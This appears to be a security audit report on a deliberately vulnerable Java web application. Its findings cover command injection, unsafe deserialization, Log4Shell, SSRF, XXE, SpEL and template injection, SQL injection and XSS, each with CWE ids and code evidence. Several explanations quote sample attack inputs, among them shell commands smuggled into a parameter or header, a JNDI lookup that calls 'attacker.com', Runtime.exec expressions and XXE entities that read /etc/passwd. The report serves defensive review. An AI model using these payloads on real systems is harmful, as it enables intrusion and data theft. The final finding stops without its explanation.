
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] RMI service exposed without authentication or access control
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-306
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 with no authentication, TLS, or client access control. Any host that can reach the port can connect, enumerate bound objects (`list()`), and invoke methods on the remote stub. Depending on the classpath (presence of gadget-chain libraries such as Commons-Collections), RMI endpoints like this are also a well-known entry point for Java deserialization attacks (e.g., via `lookup()`/`bind()` attacks or `java.rmi` deserialization of crafted objects), potentially leading to remote code execution. If the service is not intended for external clients, restrict binding to localhost (`createRegistry` bound to loopback), enable `java.rmi.server.hostname`/firewall rules, or require client authentication.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The user-controlled `filepath` request parameter is concatenated into a string passed to `sh -c`, so any shell metacharacters are interpreted. An attacker sends `GET /codeinject?filepath=/tmp;cat /etc/passwd` to execute arbitrary commands on the server, leading to full system compromise.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a `sh -c` command. By sending `Host: hacked by joychou;cat /etc/passwd`, an attacker executes arbitrary shell commands on the server.

### [LOW] Blacklist-based command filtering (weak mitigation)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-184
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Security relies on a blacklist (`cmdFilter`), which is commonly bypassable (e.g., encodings, alternate metacharacters not blacklisted, command substitution syntax if not covered). Blacklist filtering for command injection is fragile and prone to bypass; proper design would avoid `sh -c` entirely or use strict allowlist validation.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin in CORS with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-30`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects an attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` while enabling `Access-Control-Allow-Credentials: true`. Any origin is allowed, so an attacker-hosted page can issue cross-origin requests with the victim's cookies and read the response (containing personal info), fully defeating same-origin policy protection.

### [HIGH] Origin Whitelist Bypass via Unvalidated Reflected Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-116`
- **CWE**: CWE-346
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
return LoginUtils.getUserInfo2JsonStr(request);
```
- **Explanation**: When the `Origin` header is absent, the check is bypassed entirely, yet the code still sets `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials: true` (with empty ACAO). More importantly, the check depends on `SecurityUtil.checkURL`; any weakness in that validation (e.g., substring or suffix matching) leads to a credentials-allowed CORS bypass on an endpoint that returns user info. Requests with a non-null attacker origin failing the check are rejected, but the empty-origin path plus reflected origin with credentials constitutes a misconfiguration exposing authenticated responses cross-origin if checkURL can be bypassed (e.g., `https://joychou.org.attacker.com` or `https://attacker.com/joychou.org` under weak matching).

### [MEDIUM] CSRF Token Exposure via CORS-Enabled Endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:66-68`
- **CWE**: CWE-352
- **Evidence**:
```
@GetMapping("/sec/webMvcConfigurer")
public CsrfToken getCsrfToken_01(CsrfToken token) {
    return token;
}
```
- **Explanation**: This endpoint returns the raw CSRF token in the response body, and per the comments the `CorsConfig` WebMvcConfigurer applies a custom (lenient) CORS check that allows additional subdomains ("额外支持一级域名"). An attacker on any allowed subdomain (or via a subdomain takeover of a wildcard DNS domain) can read the victim's CSRF token cross-origin, defeating CSRF protections for all state-changing requests. The same applies to `/sec/originFilter` (lines 87–90) whose `OriginFilter` supports the same lenient origin checking.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The raw `rememberMe` cookie value is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class allow-list. Any unauthenticated attacker can supply a ysoserial gadget payload (e.g., CommonsCollections, as noted in the code comment) to achieve remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enableDefaultTyping (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    ...
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` allows the attacker-controlled `payload` string to specify arbitrary classes (`["class.name", {...}]`), enabling known Jackson deserialization gadget chains (e.g., JNDI-based gadgets like `JndiRealmFactory` referenced in the comment at line 87) leading to remote code execution. The endpoint is unauthenticated and the input is fully attacker-controlled.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint relies on `AntObjectInputStream`, which per the comment uses a blacklist to block gadget classes. Blacklist-based deserialization filters are inherently bypassable — any gadget class not on the list (new/obscure chains, or classes from other libraries on the classpath) still permits RCE. A class allow-list (or not deserializing untrusted data at all) is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson deserialization leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java`:23
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: Untrusted POST body is parsed by fastjson with autoType enabled (no `Feature` restrictions or safeMode). An attacker sends a JSON payload containing `{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl", "_bytecodes":["<malicious class>"], ...}` (as demonstrated by the hardcoded exploit payload at lines 32–33 using `Feature.SupportNonPublicField`). Fastjson instantiates the attacker-specified class and invokes its getters, executing the embedded bytecode's static initializer → arbitrary command execution/RCE on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload via attacker-controlled `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled (multipart filename header) and may contain `../` (e.g., `../../webapps/app/shell.jsp`). Files are written outside `/tmp/` to arbitrary server paths. Since the `/file/upload` endpoint performs no file-type validation at all, an attacker can also plant executable files (e.g., JSP webshells) to achieve remote code execution. The same flaw exists at line 144 (`Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename())`) and line 92/107 in `uploadPicture`, where traversal in the filename bypasses the suffix whitelist logic (whitelist is applied to the raw filename rather than a sanitized basename) and `deleteFile(filePath)` can be turned into arbitrary file deletion by uploading with a traversal filename that fails validation.

### [MEDIUM] Arbitrary file deletion via failed upload in picture endpoint
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
```
- **Explanation**: An attacker uploads with a traversal filename such as `../../../home/user/important.txt.bad` to any path whose suffix isn't whitelisted; validation fails and `deleteFile` deletes the target file anywhere on the filesystem the process can write, enabling denial of service (e.g., deleting config, lock, or application files).

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT session cookie lacks HttpOnly attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT auth token is stored in a cookie without `HttpOnly`. If any XSS vulnerability exists elsewhere in the application, injected JavaScript can read `document.cookie` and exfiltrate the bearer token, allowing session hijacking. (No other confirmed vulnerability: the JWT parsing/validation logic resides in `JwtUtils`, which is not shown, so signature-verification issues cannot be confirmed from this file.)

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4j JNDI lookup injection (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 / CWE-502
- **Evidence**:
```
private static final Logger logger = LogManager.getLogger("Log4j");

@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly into a Log4j 2 logger. With Log4j versions ≤ 2.14.1 (pre-2.15) and default message lookup enabled, a request such as `/log4j?token=${jndi:ldap://attacker.com/exploit}` causes the JNDI lookup to resolve during logging, making the server connect to the attacker's LDAP/RMI server and load a remote class — resulting in unauthenticated remote code execution. Even though `logger.error` is used, exploitation depends on the effective log level of the `Log4j` logger (default ERROR level configurations allow it). Remediation: upgrade to Log4j ≥ 2.17.0 (or 2.15+ with mitigations), or remove JNDI lookups (`log4j2.formatMsgNoLookups=true`), and avoid logging raw user input.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal / Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The `filepath` request parameter is used directly to build a file path with no validation or canonicalization. An attacker can supply `../../../../../etc/passwd` (or an absolute path like `/etc/shadow`) to read arbitrary files readable by the application user; contents are returned Base64-encoded, giving full arbitrary file read on the server. The `/sec` endpoint filters, but `/vul` is completely unfiltered.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:22-26
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The attacker-controlled HTTP request body is executed directly by the QLExpress engine with no sandbox restrictions (no `QLExpressRunStrategy` hardening on `/vuln1`). QLExpress allows arbitrary Java method invocation, e.g. loading a remote class via `URLClassLoader` (as shown in the code comment) or calling `Runtime.getRuntime().exec(...)`, resulting in unauthenticated remote code execution.

### [LOW] Incomplete sandbox in "secure" endpoint allows reflection bypass
- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:36-40
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: The blacklist-based `setForbidInvokeSecurityRiskMethods` blocklist is known to be bypassable (e.g., via reflection through non-blacklisted classes/methods, or constructors/new instance paths), so attacker-controlled expressions may still invoke arbitrary methods. The protection should be a whitelist-based sandbox with `setSandBox`/precise control; as written it is a fragile denylist and the endpoint still evaluates attacker input.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec`. Any unauthenticated user can execute arbitrary operating system commands, e.g. `GET /rce/runtime/exec?cmd=id`, and read the output in the response.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: User-controlled `cmd` is passed to `/bin/sh -c`, allowing arbitrary command execution with output returned, e.g. `GET /rce/ProcessBuilder?cmd=cat+/etc/passwd`.

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a `load()` call evaluated by the Nashorn JS engine. An attacker hosts a malicious JS file that calls `java.lang.Runtime.getRuntime().exec(...)`, points `jsurl` at it, and achieves arbitrary remote code execution on the server.

### [CRITICAL] Insecure Deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows instantiating arbitrary classes via tags like `!!javax.script.ScriptEngineManager` with a remote URLClassLoader payload, resulting in unauthenticated remote code execution (see yaml-payload gadget).

### [CRITICAL] Arbitrary Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code. An attacker sends `GET /rce/groovy?content="id".execute().text` (or any script) to execute arbitrary code with the server's privileges.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC query via string concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
...
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query executed via a `Statement`. An attacker can inject arbitrary SQL (e.g., `?username=' OR '1'='1' --`) to bypass the WHERE clause, dump the `users` table (including password hashes), or use stacked/UNION queries depending on driver configuration to extract or modify data.

### [CRITICAL] SQL Injection despite use of PreparedStatement (concatenated SQL)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: `PreparedStatement` provides no protection here because user input is concatenated into the SQL string before it is prepared — no `?` placeholder is used. The same `OR '1'='1` injection applies, leading to full data exposure or manipulation.

### [HIGH] SQL Injection in MyBatis mapper (string substitution)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The raw `username` parameter is passed to a MyBatis mapper explicitly documented (in the code comments at line 179) as building `select * from users where username = '${username}'` via `${}` string substitution. Attackers inject arbitrary SQL, e.g. `?username=joychou' or '1'='1`, returning all user records and enabling data exfiltration.

### [HIGH] SQL Injection in MyBatis LIKE query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Per the comment at line 189, the mapper uses `'%${username}%'`-style string substitution. An attacker can close the quote and inject ` or '1'='1` (or UNION-based payloads) to retrieve the entire `users` table.

### [HIGH] SQL Injection in ORDER BY clause
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into the `ORDER BY` clause (`order by ${sort}`), where placeholders cannot be parameterized. As documented in the comment at line 199, an attacker can inject `sort=id desc--` and, since ORDER BY injection cannot be parameterized, combine it with UNION SELECT or boolean/error-based payloads (e.g. `sort=(case when (condition) then id else username end)`) to extract arbitrary database contents.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` parameter is fetched with no validation at all. `URLConnection` follows redirects and supports `file`, `ftp`, `jar`, `netdoc` protocols, so an attacker can read local files (`file:///etc/passwd`), scan internal hosts, and hit internal services (e.g., cloud metadata endpoints), leading to sensitive data disclosure and internal network compromise.

### [CRITICAL] SSRF via user-controlled URL in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No protocol or host validation. Attackers can request internal-only URLs and read the response body, enabling access to internal services, cloud metadata credentials, and internal port scanning.

### [CRITICAL] SSRF with file read via arbitrary URL in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
```
- **Explanation**: The raw user-supplied URL is opened with `URL.openStream()` and its content is streamed back in the HTTP response. `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/`, etc. allow arbitrary local file read and internal service access with full content disclosure.

### [HIGH] SSRF via user-controlled URL in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The attacker-controlled URL is fetched with no checks and follows redirects by default, allowing requests to internal hosts/services (including via redirects even from a benign-looking URL) and response disclosure.

### [HIGH] SSRF via user-controlled URL in `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which bans redirects), this endpoint uses `RequestHttp` with no redirect restriction and no URL validation, letting attackers reach internal endpoints and read responses.

### [HIGH] SSRF via user-controlled URL in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get` is called directly on the user-supplied URL with no validation, allowing full-response SSRF against internal network services.

### [MEDIUM] DNS rebinding bypass in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 (TOCTOU DNS rebinding)
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL is validated by resolving the hostname, then fetched separately. Because DNS caching is explicitly disabled, an attacker controlling a DNS server can return a safe public IP during validation and a private/internal IP during the actual fetch, bypassing the blacklist check and reaching internal services.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (RCE) via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-controlled `template` request parameter is passed directly as the Velocity template to evaluate. An attacker can inject Velocity directives that invoke arbitrary Java methods, e.g. `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("calc")`, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection via user-controlled expression
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` request parameter is parsed and evaluated as a SpEL expression with the default `StandardEvaluationContext`, which allows type references and method invocation. An attacker can send e.g. `T(java.lang.Runtime).getRuntime().exec("...")` to achieve remote code execution on the server.

### [CRITICAL] SpEL Injection via template expression
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```java
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **CWE**: CWE-917
- **Explanation**: Although a `TemplateParserContext` is used, the evaluation context is still a `StandardEvaluationContext` permitting type/method access. An attacker submits `#{T(java.lang.Runtime).getRuntime().exec('id')}` (or any expression wrapped in `#{}`) to execute arbitrary commands via the `/spel/vuln2` endpoint, resulting in full server compromise.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via unvalidated user-supplied URL
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` parameter is concatenated directly into the Spring `redirect:` view name with no whitelist or validation. An attacker can craft `http://host/urlRedirect/redirect?url=https://evil.com` and users clicking the link are redirected to an attacker-controlled site, enabling phishing and credential theft.

### [HIGH] Open Redirect via Location header injection
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is set directly as the `Location` header with no validation, causing a 301 redirect to any attacker-supplied URL. Combined with the permanent 301 status, this is especially effective for phishing/cache poisoning.

### [HIGH] Open Redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with unvalidated user input, allowing arbitrary off-site redirects (`?url=https://evil.com`). An attacker can abuse the trusted application domain for phishing or redirect-based attacks.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned in the HTTP response body without any HTML encoding. With `@ResponseBody` returning `String` and default text/html content, an attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>`; when a victim clicks it, arbitrary JavaScript executes in the site's context (cookie theft, session hijacking).

### [HIGH] Stored XSS via cookie value in `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The raw value of the `xss` cookie is reflected back unescaped into the response body (the cookie itself is set unfiltered at line 43). An attacker who can set or fix a victim's cookie value (e.g., via `/xss/stored/store?xss=<script>...</script>` or a subdomain cookie-injection attack) achieves persistent/stored XSS executing in the victim's browser on this domain.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, disabling XStream's type security framework. An attacker can POST a crafted XML payload (Content-Type: application/xml) instantiating dangerous gadget classes on the classpath (e.g., `java.lang.ProcessBuilder`, `EventHandler`, dynamic proxy chains), achieving remote code execution on the server. This affects all XStream versions when AnyTypePermission is granted, as the comment itself acknowledges.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity Injection in `/xxe/xmlReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The XMLReader is created with default settings, which allow external DTDs and entities. An attacker submits a request body containing a DOCTYPE with an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`), causing the parser to fetch local files or internal URLs — leading to file disclosure or SSRF. The exception is logged, so this is at minimum a blind XXE; with the entity reflected anywhere it becomes direct file read.

### [HIGH] XML External Entity Injection in `/xxe/SAXBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: JDOM SAXBuilder with default configuration resolves external entities from attacker-controlled POST body, enabling local file read and SSRF.

### [HIGH] XML External Entity Injection in `/xxe/SAXReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader with defaults resolves external entities in the attacker-supplied body, enabling file disclosure and SSRF.

### [HIGH] XML External Entity Injection in `/xxe/SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default SAXParserFactory enables external entity resolution; attacker-controlled XML triggers local file read or internal network requests.

### [HIGH] XML External Entity Injection in `/xxe/Digester/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Commons Digester parses attacker-controlled XML with default (entity-resolving) configuration, allowing file disclosure and SSRF.

### [HIGH] XML External Entity Injection in `/xxe/DocumentBuilder/vuln` (with reflected output)
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: Default DocumentBuilderFactory resolves external entities, and the parsed node values (lines 246-255) are returned in the HTTP response, making this a non-blind XXE: an attacker directly reads arbitrary local files (e.g., `/etc/passwd`, application credentials) via `<!ENTITY xxe SYSTEM "file:///etc/passwd">` placed in a child node. Also enables SSRF against internal services.

### [HIGH] XInclude-based File Disclosure/SSRF in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-294`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities or doctypes, so an attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` in the POST body to read local files or reach internal URLs.

### [HIGH] XML External Entity Injection in `/xxe/XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
